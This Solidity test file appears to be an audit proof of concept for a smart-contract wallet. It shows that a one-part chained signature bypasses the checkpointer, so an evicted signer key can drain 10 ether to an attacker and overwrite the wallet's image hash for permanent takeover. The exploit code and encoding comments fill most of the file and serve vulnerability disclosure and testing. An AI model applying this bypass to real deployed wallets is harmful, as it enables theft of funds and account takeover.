// SPDX-License-Identifier: Apache-2.0
pragma solidity ^0.8.27;

import { NexusSeqBase, SimpleCheckpointer } from "./NexusSeqBase.sol";
import { Vm } from "forge-std/Test.sol";

import { Stage1Module } from "src/Stage1Module.sol";
import { Stage2Module } from "src/Stage2Module.sol";
import { Payload } from "src/modules/Payload.sol";
import { BaseSig } from "src/modules/auth/BaseSig.sol";
import { Snapshot } from "src/modules/interfaces/ICheckpointer.sol";

/// @notice N-01: the checkpointer of the wallet configuration is never consulted when a chained
/// signature is used and the top-level "checkpointer" bit (0x40) is left unset. The checkpointer
/// address is instead read from the last chain part, where `_ignoreCheckpointer == true`, so the
/// snapshot is never fetched and the `UnusedSnapshot` protection is skipped.
/// Result: a configuration that the checkpointer already invalidated (e.g. one containing an
/// evicted / compromised key) keeps full control of the wallet on every chain where the wallet
/// has not been settled on-chain.
contract NexusCheckpointerBypassTest is NexusSeqBase {

  SimpleCheckpointer checkpointer;
  Vm.Wallet oldKey; // signer of config A (evicted by the state channel)
  Vm.Wallet newKey; // signer of config B (current config according to the checkpointer)
  address attacker = makeAddr("attacker");

  Stage1Module wallet;
  bytes32 imageA;
  bytes32 imageB;

  function setUp() public {
    _deployCore();
    checkpointer = new SimpleCheckpointer();
    oldKey = vm.createWallet("old-compromised-key");
    newKey = vm.createWallet("new-key");

    // Config A: oldKey (w=1), threshold 1, checkpoint 1, checkpointer C  -> counterfactual wallet address
    imageA = _imageHash(_leafSigner(oldKey.addr, 1), 1, 1, address(checkpointer));
    // Config B: newKey (w=1), threshold 1, checkpoint 2, checkpointer C  -> the key was rotated
    imageB = _imageHash(_leafSigner(newKey.addr, 1), 1, 2, address(checkpointer));

    wallet = Stage1Module(payable(factory.deploy(address(module), imageA)));
    vm.deal(address(wallet), 10 ether);

    // The state channel moved A -> B (signed off-chain / settled on another chain) and the
    // checkpointer now reports B as the latest configuration for this wallet.
    checkpointer.announce(address(wallet), imageB, 2);
  }

  function _drainCall() internal view returns (Payload.Call memory c) {
    c.to = attacker;
    c.value = 10 ether;
    c.behaviorOnError = Payload.BEHAVIOR_REVERT_ON_ERROR;
  }

  /// Normal (non chained) signature by the evicted config A: rejected by the checkpointer (expected).
  function test_regularSignature_isBlockedByCheckpointer() public {
    Payload.Call memory c = _drainCall();
    Payload.Decoded memory d = _decodedSingle(c, 0);
    bytes32 opHash = Payload.hashFor(d, address(wallet));

    // flag 0x44 = checkpointer bit + 1 byte checkpoint, then checkpointer, data size (0), checkpoint, threshold, tree
    bytes memory sig = abi.encodePacked(
      uint8(0x44), address(checkpointer), uint24(0), uint8(1), uint8(1), _ecdsaPart(oldKey, 1, opHash)
    );

    vm.expectRevert(abi.encodeWithSelector(BaseSig.UnusedSnapshot.selector, Snapshot(imageB, 2)));
    wallet.execute(_packSingle(c, 0), sig);
  }

  /// Chained signature encoded as documented (checkpointer moved to the top): also rejected (expected).
  function test_documentedChainedEncoding_isBlockedByCheckpointer() public {
    Payload.Call memory c = _drainCall();
    Payload.Decoded memory d = _decodedSingle(c, 0);
    bytes32 opHash = Payload.hashFor(d, address(wallet));

    bytes memory part = abi.encodePacked(uint8(0x04), uint8(1), uint8(1), _ecdsaPart(oldKey, 1, opHash));
    bytes memory sig =
      abi.encodePacked(uint8(0x41), address(checkpointer), uint24(0), uint24(part.length), part);

    vm.expectRevert(abi.encodeWithSelector(BaseSig.UnusedSnapshot.selector, Snapshot(imageB, 2)));
    wallet.execute(_packSingle(c, 0), sig);
  }

  /// BUG: same evicted config A, same payload, but encoded as a one-part chained signature whose
  /// checkpointer is placed inside the part (top-level flag 0x01, no 0x40). The checkpointer is
  /// never called and the wallet is drained.
  function test_chainedSignature_bypassesCheckpointer() public {
    Payload.Call memory c = _drainCall();
    Payload.Decoded memory d = _decodedSingle(c, 0);
    bytes32 opHash = Payload.hashFor(d, address(wallet));

    // part: flag 0x44 (checkpointer bit + 1 byte checkpoint), checkpointer address (no data is read because
    // the part is recovered with _ignoreCheckpointer = true), checkpoint 1, threshold 1, tree
    bytes memory part =
      abi.encodePacked(uint8(0x44), address(checkpointer), uint8(1), uint8(1), _ecdsaPart(oldKey, 1, opHash));
    bytes memory sig = abi.encodePacked(uint8(0x01), uint24(part.length), part);

    uint256 before = attacker.balance;
    wallet.execute(_packSingle(c, 0), sig);
    assertEq(attacker.balance - before, 10 ether, "evicted config drained the wallet");
    assertEq(address(wallet).balance, 0);
  }

  /// BUG (persistence): the evicted config can also rewrite the on-chain image hash, locking out
  /// the legitimate (rotated) signers permanently on this chain.
  function test_chainedSignature_bypassesCheckpointer_takeover() public {
    Vm.Wallet memory attackerKey = vm.createWallet("attacker-key");
    bytes32 attackerImage = _imageHash(_leafSigner(attackerKey.addr, 1), 1, 0, address(0));

    Payload.Call memory c;
    c.to = address(wallet);
    c.data = abi.encodeWithSignature("updateImageHash(bytes32)", attackerImage);
    c.behaviorOnError = Payload.BEHAVIOR_REVERT_ON_ERROR;
    Payload.Decoded memory d = _decodedSingle(c, 0);
    bytes32 opHash = Payload.hashFor(d, address(wallet));

    bytes memory part =
      abi.encodePacked(uint8(0x44), address(checkpointer), uint8(1), uint8(1), _ecdsaPart(oldKey, 1, opHash));
    bytes memory sig = abi.encodePacked(uint8(0x01), uint24(part.length), part);

    wallet.execute(_packSingle(c, 0), sig);
    assertEq(Stage2Module(payable(address(wallet))).imageHash(), attackerImage, "attacker config installed");
  }

}
